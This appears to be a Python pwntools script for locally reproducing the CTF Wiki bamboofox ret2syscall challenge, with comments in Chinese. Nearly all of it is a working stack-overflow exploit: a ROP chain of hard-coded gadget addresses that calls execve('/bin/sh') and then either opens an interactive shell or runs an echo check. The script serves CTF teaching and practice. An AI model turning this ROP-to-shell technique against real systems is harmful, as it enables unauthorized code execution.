#!/usr/bin/env python3
"""阶段 3：ret2syscall 本地复现脚本（仅针对课程 CTF Wiki 题目）。

题目来源：
    https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2syscall/bamboofox-ret2syscall
    SHA-256: d0886c2165237b999c74266dae44eeb1e206c7f4deeb25687b20e95b830d86fe

关键常量来自本仓库 cases/ret2syscall/analysis.md 中的静态分析与 GDB 实测：
    - gets 缓冲区 s 位于 ebp-0x6c，返回地址在 0x70
    - 0x080bb196 : pop eax ; ret
    - 0x0806eb90 : pop edx ; pop ecx ; pop ebx ; ret
    - 0x08049421 : int 0x80
    - "/bin/sh" 位于 0x080be408（.rodata）

目标系统调用（i386）：
    execve("/bin/sh", NULL, NULL)
    系统调用号 eax = 0xb
    ebx = filename（这里为 "/bin/sh" 的地址）
    ecx = argv = 0
    edx = envp = 0

本脚本只启动本地题目进程，不连接任何外部服务。
"""

from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

from pwn import ELF, context, p32, process

CASE_DIR = Path(__file__).resolve().parent
DEFAULT_TARGET = CASE_DIR / "target" / "rop"

# --- 题目常量（来源见模块文档与 analysis.md） ---
BUF_TO_SAVED_EBP = 0x6C  # gets 缓冲区到保存的 ebp
RET_OFFSET = BUF_TO_SAVED_EBP + 4  # 覆盖到 main 返回地址 = 0x70
POP_EAX_RET = 0x080BB196  # pop eax ; ret
POP_EDX_ECX_EBX_RET = 0x0806EB90  # pop edx ; pop ecx ; pop ebx ; ret
INT_0X80 = 0x08049421  # int 0x80
BIN_SH = 0x080BE408  # .rodata 中的 "/bin/sh"
SYS_EXECVE = 0xB  # i386 execve 系统调用号


def build_payload() -> bytes:
    """按执行顺序构造 ROP 链。"""
    payload = b"A" * RET_OFFSET
    payload += p32(POP_EAX_RET) + p32(SYS_EXECVE)
    payload += p32(POP_EDX_ECX_EBX_RET) + p32(0) + p32(0) + p32(BIN_SH)
    payload += p32(INT_0X80)
    return payload


def wait_for(io, needle: bytes, timeout: float, what: str) -> bool:
    """等待指定输出，区分超时、EOF 与其他异常。"""
    try:
        data = io.recvuntil(needle, timeout=timeout)
    except EOFError:
        print(f"[!] 进程在等待{what}时意外结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 等待{what}时出错：{exc}", file=sys.stderr)
        return False
    if needle not in data:
        print(f"[!] 等待{what}超时（{timeout}s）", file=sys.stderr)
        return False
    return True


def run_check(io, timeout: float, delay: float) -> bool:
    """向 execve 启动的 shell 发送可观察命令，并核对输出。

    gets 使用 stdio 缓冲，若命令与 payload 同时到达，可能被 gets 的输入
    缓冲一并读走。程序在 gets 之后没有输出可供同步，因此等待一小段时间，
    让程序完成 ROP 并进入 execve 后再发送命令。
    """
    marker = b"STAGE3_OK_42"
    time.sleep(delay)
    try:
        io.sendline(b"echo STAGE3_OK_$((40 + 2))")
    except (EOFError, OSError) as exc:
        print(f"[!] 发送验证命令失败（进程可能已退出）：{exc}", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 发送验证命令时出错：{exc}", file=sys.stderr)
        return False
    try:
        out = io.recvuntil(marker, timeout=timeout)
    except EOFError:
        print("[!] shell 在返回标记前结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 读取 shell 输出时出错：{exc}", file=sys.stderr)
        return False
    if marker not in out:
        print(f"[!] 未在 {timeout}s 内看到 {marker.decode()}", file=sys.stderr)
        return False
    try:
        io.sendline(b"exit")
    except Exception:
        pass  # 进程可能已退出；不影响验证结果
    return True


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2syscall 本地复现（阶段 3）")
    parser.add_argument(
        "--target",
        type=Path,
        default=DEFAULT_TARGET,
        help=f"题目二进制路径（默认：{DEFAULT_TARGET}）",
    )
    parser.add_argument(
        "--check",
        action="store_true",
        help="非交互模式：在 shell 中执行 echo 并核对标记",
    )
    parser.add_argument(
        "--timeout", type=float, default=5.0, help="接收输出超时秒数（默认 5）"
    )
    parser.add_argument(
        "--delay",
        type=float,
        default=0.3,
        help="发送验证命令前的等待秒数，避开 gets 的 stdio 预读（默认 0.3）",
    )
    args = parser.parse_args()

    target = args.target.resolve()
    if not target.is_file():
        print(f"[!] 未找到题目文件：{target}", file=sys.stderr)
        print(
            "[!] 请按 analysis.md 的“题目获取”一节下载，并核对 SHA-256。",
            file=sys.stderr,
        )
        return 2

    try:
        context.binary = ELF(str(target), checksec=False)
    except Exception as exc:
        print(f"[!] 无法解析 ELF：{exc}", file=sys.stderr)
        return 2
    context.log_level = "info"
    if context.binary.arch != "i386":
        print(f"[!] 预期 i386，实际为 {context.binary.arch}", file=sys.stderr)
        return 2

    payload = build_payload()
    print(f"[*] payload 长度：{len(payload)} 字节")
    print(
        f"[*] chain: pop eax={POP_EAX_RET:#x}, "
        f"pop edx/ecx/ebx={POP_EDX_ECX_EBX_RET:#x}, "
        f"int 0x80={INT_0X80:#x}, /bin/sh={BIN_SH:#x}"
    )

    try:
        io = process([str(target)])
    except Exception as exc:
        print(f"[!] 启动本地题目进程失败：{exc}", file=sys.stderr)
        return 1

    try:
        if not wait_for(io, b"What do you plan to do?", args.timeout, "题目提示"):
            return 1
        try:
            io.sendline(payload)
        except (EOFError, OSError) as exc:
            print(f"[!] 发送 payload 失败（进程可能已退出）：{exc}", file=sys.stderr)
            return 1

        if args.check:
            if run_check(io, args.timeout, args.delay):
                print("[+] 验证通过：execve 启动的 shell 执行了 echo STAGE3_OK_42")
                return 0
            print("[!] 验证失败：未确认 execve('/bin/sh') 成功", file=sys.stderr)
            return 1

        io.interactive()
        return 0
    finally:
        io.close()


if __name__ == "__main__":
    raise SystemExit(main())
